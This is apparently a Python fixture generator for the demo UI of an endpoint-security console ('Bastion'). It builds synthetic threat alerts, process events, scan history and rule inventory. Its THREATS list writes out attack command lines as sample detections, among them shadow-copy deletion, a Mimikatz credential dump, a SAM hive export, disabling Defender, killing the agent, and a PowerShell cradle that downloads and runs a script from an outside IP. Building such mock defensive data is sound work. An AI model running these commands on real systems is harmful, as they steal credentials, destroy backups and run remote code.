#!/usr/bin/env python3
"""Generates fixtures.json for the console mock agent (UI development/demos).

    python tools/mock_agent/gen_fixtures.py [output]

The data is synthetic but realistic: threats from the shipped rules, process
events, running processes, scan history and the rule inventory read from
rules/sigma and rules/yara.
"""
import json
import pathlib
import random
import sys
import time

import yaml

ROOT = pathlib.Path(__file__).resolve().parents[2]
random.seed(7)
NOW = int(time.time() * 1000)
MIN = 60_000
HOUR = 60 * MIN
DAY = 24 * HOUR

USERS = ["CONTOSO\\a.nguyen", "CONTOSO\\j.smith", "NT AUTHORITY\\SYSTEM", "CONTOSO\\svc-backup"]
BENIGN = [
    ("C:\\Windows\\explorer.exe", "C:\\Windows\\Explorer.EXE", "C:\\Windows\\System32\\userinit.exe"),
    ("C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe",
     "\"C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe\" --type=renderer --lang=en-US",
     "C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe"),
    ("C:\\Windows\\System32\\svchost.exe", "C:\\Windows\\system32\\svchost.exe -k netsvcs -p -s Schedule",
     "C:\\Windows\\System32\\services.exe"),
    ("C:\\Program Files\\Microsoft Office\\root\\Office16\\EXCEL.EXE",
     "\"C:\\Program Files\\Microsoft Office\\root\\Office16\\EXCEL.EXE\" \"C:\\Users\\a.nguyen\\Documents\\Q3 forecast.xlsx\"",
     "C:\\Windows\\explorer.exe"),
    ("C:\\Program Files\\Git\\cmd\\git.exe", "git fetch --all --prune", "C:\\Program Files\\Microsoft VS Code\\Code.exe"),
    ("C:\\Windows\\System32\\conhost.exe", "\\??\\C:\\Windows\\system32\\conhost.exe 0xffffffff -ForceV1",
     "C:\\Windows\\System32\\cmd.exe"),
    ("C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
     "powershell.exe -NoProfile -Command Get-Service | Where Status -eq Running", "C:\\Windows\\explorer.exe"),
    ("C:\\Program Files\\Microsoft VS Code\\Code.exe", "\"C:\\Program Files\\Microsoft VS Code\\Code.exe\" --type=utility",
     "C:\\Program Files\\Microsoft VS Code\\Code.exe"),
    ("C:\\Windows\\System32\\taskhostw.exe", "taskhostw.exe {222A245B-E637-4AE9-A93F-A59CA119A75E}",
     "C:\\Windows\\System32\\svchost.exe"),
    ("C:\\Windows\\System32\\msiexec.exe", "C:\\Windows\\system32\\msiexec.exe /V", "C:\\Windows\\System32\\services.exe"),
    ("C:\\Program Files\\Microsoft\\Teams\\ms-teams.exe", "\"ms-teams.exe\" --system-initiated",
     "C:\\Windows\\explorer.exe"),
]

THREATS = [
    ("sigma", "Shadow Copy Deletion", "35e11acc-6255-49e8-8e8d-c5cd3f30659b", "critical", "blocked", "mitigated",
     "C:\\Windows\\System32\\vssadmin.exe", "vssadmin.exe Delete Shadows /All /Quiet",
     "C:\\Users\\Public\\Libraries\\svcupd.exe", "T1490", ["impact"]),
    ("yara", "Bastion_Ransomware_WannaCry (+1 more)", "builtin:ransomware.yar:Bastion_Ransomware_WannaCry", "critical",
     "blocked, deleted", "mitigated", "C:\\Users\\Public\\Libraries\\svcupd.exe", "", "C:\\Windows\\explorer.exe", "T1486", []),
    ("sigma", "Mimikatz Command Line", "ed91f37d-5e1d-4522-a58c-ea112a705d5e", "critical", "blocked", "mitigated",
     "C:\\Users\\j.smith\\Downloads\\m64.exe", "m64.exe \"privilege::debug\" \"sekurlsa::logonpasswords\" exit",
     "C:\\Windows\\System32\\cmd.exe", "T1003", ["credential-access"]),
    ("sigma", "PowerShell Download Cradle", "41cc2654-2144-4b9d-a91f-0675d7a010b5", "high", "blocked", "mitigated",
     "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
     "powershell -nop -c \"IEX (New-Object Net.WebClient).DownloadString('http://185.193.88.4/a.ps1')\"",
     "C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE", "T1059.001,T1105", ["execution", "command-and-control"]),
    ("sigma", "Office Application Spawning Shell or LOLBin", "6dabdfee-1503-4fa0-a2f4-c39b01304219", "high", "killed",
     "mitigated", "C:\\Windows\\System32\\cmd.exe", "cmd.exe /c powershell -w hidden -enc SQBFAFgA...",
     "C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE", "T1204.002,T1059", ["execution"]),
    ("tamper", "Attempt to terminate or inject into the Bastion agent", "bastion.tamper.1", "high", "blocked", "mitigated",
     "C:\\Windows\\System32\\taskkill.exe", "taskkill /f /im BastionAgent.exe", "C:\\Windows\\System32\\cmd.exe",
     "T1562.001", []),
    ("yara", "Bastion_Test_EICAR", "builtin:eicar.yar:Bastion_Test_EICAR", "low", "deleted", "mitigated",
     "C:\\Users\\a.nguyen\\AppData\\Local\\Temp\\bastion-eicar-test.com", "", "", "", []),
    ("sigma", "Suspicious Scheduled Task Creation", "50dfc0f3-904d-4d65-be08-aeb1379a8282", "medium", "alert", "active",
     "C:\\Windows\\System32\\schtasks.exe",
     "schtasks /create /sc minute /mo 30 /tn \"OneDrive Sync\" /tr C:\\Users\\j.smith\\AppData\\Roaming\\sync.exe",
     "C:\\Windows\\System32\\cmd.exe", "T1053.005", ["persistence", "execution"]),
    ("sigma", "PowerShell Encoded Command", "9fdc8524-7bb8-4171-993c-f9060ab1e56e", "medium", "alert", "active",
     "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
     "powershell.exe -ExecutionPolicy Bypass -enc JABzAD0ATgBlAHcALQBPAGIAagBlAGMAdAA=",
     "C:\\Windows\\System32\\wbem\\WmiPrvSE.exe", "T1059.001,T1027", ["execution", "defense-evasion"]),
    ("yara", "Bastion_Webshell_ASPX_Command", "builtin:webshells.yar:Bastion_Webshell_ASPX_Command", "critical",
     "deleted", "mitigated", "C:\\inetpub\\wwwroot\\aspnet_client\\system_web\\shell.aspx", "", "", "T1505.003", []),
    ("sigma", "Active Directory Reconnaissance", "e15231b0-9836-4d49-bb17-3c8dbf26bb83", "medium", "alert", "resolved",
     "C:\\Windows\\System32\\net.exe", "net group \"domain admins\" /domain", "C:\\Windows\\System32\\cmd.exe",
     "T1087.002,T1482", ["discovery"]),
    ("sigma", "Whoami Privilege Discovery", "deeb32a5-5d6d-4092-b7d1-a26d7390cfc7", "low", "alert", "resolved",
     "C:\\Windows\\System32\\whoami.exe", "whoami /all", "C:\\Windows\\System32\\cmd.exe", "T1033", ["discovery"]),
    ("sigma", "Credential Hive Export with Reg.exe", "30564292-b97e-4152-9383-080c55c9933e", "high", "blocked",
     "mitigated", "C:\\Windows\\System32\\reg.exe", "reg save HKLM\\SAM C:\\ProgramData\\s.hiv",
     "C:\\Windows\\System32\\cmd.exe", "T1003.002", ["credential-access"]),
    ("sigma", "Microsoft Defender Tampering", "156e2af7-8de0-4636-aa4b-e6074514c9f1", "high", "blocked", "mitigated",
     "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
     "powershell Set-MpPreference -DisableRealtimeMonitoring $true", "C:\\Windows\\System32\\cmd.exe", "T1562.001",
     ["defense-evasion"]),
]


def sigma_rules():
    out = []
    for f in sorted((ROOT / "rules" / "sigma").glob("*.yml")):
        r = yaml.safe_load(f.read_text())
        out.append({"id": r["id"], "title": r["title"], "level": r.get("level", "medium"), "status": r.get("status", ""),
                    "description": r.get("description", ""), "author": r.get("author", ""), "tags": r.get("tags", []),
                    "source": "builtin/" + f.name, "builtin": True, "supported": True, "error": "", "enabled": True})
    out.append({"id": "custom:lateral_wmi.yml", "title": "WMI Event Consumer Persistence", "level": "high",
                "status": "experimental", "description": "Custom rule imported by the SOC.", "author": "SOC", "tags": [],
                "source": "custom/lateral_wmi.yml", "builtin": False, "supported": False,
                "error": "logsource category 'wmi_event' is not supported (only process_creation)", "enabled": True})
    return out


def yara_files():
    import re
    files = []
    for f in sorted((ROOT / "rules" / "yara").glob("*.yar")):
        names = re.findall(r"^rule\s+(\w+)", f.read_text(), re.M)
        files.append({"name": f.name, "path": "C:\\Program Files\\Bastion\\Rules\\yara\\" + f.name, "builtin": True,
                      "ok": True, "error": "", "rules": [{"name": n, "enabled": True} for n in names]})
    files.append({"name": "apt_custom.yar", "path": "C:\\ProgramData\\Bastion\\Rules\\yara\\apt_custom.yar",
                  "builtin": False, "ok": True, "error": "",
                  "rules": [{"name": "SOC_Loader_Stage2", "enabled": True}, {"name": "SOC_Implant_Config", "enabled": False}]})
    return files


def main():
    out = pathlib.Path(sys.argv[1]) if len(sys.argv) > 1 else pathlib.Path(__file__).with_name("fixtures.json")
    threats = []
    for i, t in enumerate(THREATS):
        engine, name, rid, sev, action, status, path, cmd, parent, mitre, tactics = t
        ts = NOW - int((i * 2.7 + random.random()) * HOUR)
        details = {"tactics": tactics, "sensor": "kernel", "integrity": "High" if engine != "yara" else "",
                   "references": [], "falsepositives": ["Administrative activity (verify with the user)"] if engine == "sigma" else [],
                   "ruleSource": "builtin/" + rid}
        if engine == "yara":
            details = {"source": "on-execute" if "blocked" in action else "scan",
                       "matches": [{"rule": name.split(" ")[0], "namespace": rid.rsplit(":", 1)[0], "severity": sev,
                                    "description": ""}], "md5": "", "sha1": ""}
        if engine == "tamper":
            details = {"kind": 1, "targetPid": 3412, "access": "0x00000001", "target": ""}
        threats.append({"id": 500 - i, "ts": ts, "engine": engine, "ruleId": rid, "ruleName": name, "severity": sev,
                        "status": status, "action": action, "path": path, "pid": 4000 + i * 37, "commandLine": cmd,
                        "user": random.choice(USERS[:2]), "parentImage": parent,
                        "sha256": "%064X" % random.getrandbits(256), "description": "", "mitre": mitre, "details": details,
                        "eventId": 90000 + i, "resolvedTs": ts + HOUR if status == "resolved" else 0})
    sev_counts = {}
    for t in threats:
        sev_counts[t["severity"]] = sev_counts.get(t["severity"], 0) + 1

    days = []
    for d in range(13, -1, -1):
        ts = NOW - d * DAY
        day = {"date": time.strftime("%Y-%m-%d", time.localtime(ts / 1000)),
               "critical": random.choice([0, 0, 0, 1, 2]), "high": random.choice([0, 1, 2, 3]),
               "medium": random.choice([0, 1, 2, 4]), "low": random.choice([0, 1, 1, 2]), "informational": 0,
               "events": random.randint(4200, 9800)}
        day["total"] = day["critical"] + day["high"] + day["medium"] + day["low"]
        days.append(day)

    events = []
    for i in range(400):
        img, cmd, parent = random.choice(BENIGN)
        verdict = "allowed"
        if i in (3, 41, 97):
            t = THREATS[[0, 2, 3][[3, 41, 97].index(i)]]
            img, cmd, parent, verdict = t[6], t[7], t[8], "blocked"
        events.append({"id": 120000 - i, "ts": NOW - i * random.randint(2000, 9000), "pid": random.randint(800, 30000),
                       "ppid": random.randint(400, 9000), "session": 1, "image": img, "commandLine": cmd,
                       "parentImage": parent, "user": random.choice(USERS), "integrity": random.choice(["Medium", "High", "System"]),
                       "verdict": verdict, "sensor": "kernel", "threats": 1 if verdict != "allowed" else 0})

    processes = []
    for i, (img, cmd, parent) in enumerate(BENIGN * 4):
        processes.append({"pid": 600 + i * 113, "ppid": 500 + i * 7, "image": img, "commandLine": cmd, "parentImage": parent,
                          "user": random.choice(USERS), "integrity": random.choice(["Medium", "High", "System"]),
                          "session": 1, "elevated": False, "ts": NOW - random.randint(1, 600) * MIN, "exited": False})

    scans = []
    for i in range(9):
        started = NOW - i * DAY - 3 * HOUR
        typ = "full" if i % 4 == 2 else "quick"
        files = random.randint(180000, 420000) if typ == "full" else random.randint(2400, 9100)
        scans.append({"id": 60 - i, "type": typ, "target": "All fixed drives" if typ == "full" else "Quick scan locations",
                      "trigger": "schedule" if i % 2 else "user", "started": started,
                      "finished": started + (random.randint(1800, 5400) if typ == "full" else random.randint(40, 180)) * 1000,
                      "files": files, "detections": 1 if i == 3 else 0, "errors": random.randint(0, 12),
                      "skipped": random.randint(10, 900), "bytes": files * random.randint(150_000, 600_000),
                      "status": "completed" if i != 5 else "cancelled"})

    policy = {"protectMode": True, "responseLevel": "high", "preventionVerdicts": True, "onExecuteScan": True,
              "syncScanMaxMB": 4, "maxScanFileMB": 64, "scanThreads": 0, "scheduledScan": True, "scheduledScanHour": 12,
              "scheduledScanMinute": 30, "scheduledScanType": "quick",
              "exclusions": ["D:\\BuildCache", "%ProgramFiles%\\Veeam\\Backup"], "tamperProtection": True,
              "eventRetentionDays": 14, "disabledSigmaRules": [], "disabledYaraRules": []}
    sigma = sigma_rules()
    status = {
        "version": "1.0.0.142", "product": "Bastion Endpoint Security", "computer": "FIN-WS-0142",
        "os": "Windows 11 Enterprise 23H2 (build 22631)", "uptimeMs": 3 * DAY + 5 * HOUR, "sensor": "kernel",
        "driver": {"connected": True, "error": "", "version": 65536, "protocol": 4, "capabilities": 15,
                   "protectionFlags": 7, "eventsSent": 1843311, "eventsDropped": 0, "tamperBlocked": 3,
                   "processesBlocked": 9, "verdictTimeouts": 0, "queueDepth": 0},
        "protected": True, "policy": policy, "maintenance": {"active": False, "until": 0}, "hasPassphrase": True,
        "rules": {"sigma": len([r for r in sigma if r["supported"]]), "sigmaTotal": len(sigma),
                  "yara": sum(len(f["rules"]) for f in yara_files()) - 1},
        "counters": {"eventsProcessed": 1843311, "processesBlocked": 9,
                     "threatsActive": len([t for t in threats if t["status"] == "active"]),
                     "threats24h": 7, "eventsToday": 8732, "runningProcesses": 214, "suppressedThreats": 0},
        "scan": dict(scans[0], running=False, currentPath=""), "lastScan": scans[0], "clients": 1,
    }
    fixtures = {
        "status": status,
        "dashboard": {"days": days, "severity": sev_counts, "engines": {"sigma": 10, "yara": 3, "tamper": 1},
                      "topRules": [], "status": {"active": 2, "mitigated": 10, "resolved": 2}, "recent": threats[:6],
                      "eventsToday": 8732},
        "threats": threats,
        "events": events,
        "processes": processes,
        "scans": scans,
        "rules": {"sigma": sigma, "yara": {"files": yara_files(), "ruleCount": status["rules"]["yara"]},
                  "paths": {"customSigma": "C:\\ProgramData\\Bastion\\Rules\\sigma",
                            "customYara": "C:\\ProgramData\\Bastion\\Rules\\yara",
                            "builtinSigma": "C:\\Program Files\\Bastion\\Rules\\sigma",
                            "builtinYara": "C:\\Program Files\\Bastion\\Rules\\yara"}},
        "policy": policy,
    }
    out.write_text(json.dumps(fixtures, indent=1))
    print(f"wrote {out}")


if __name__ == "__main__":
    main()
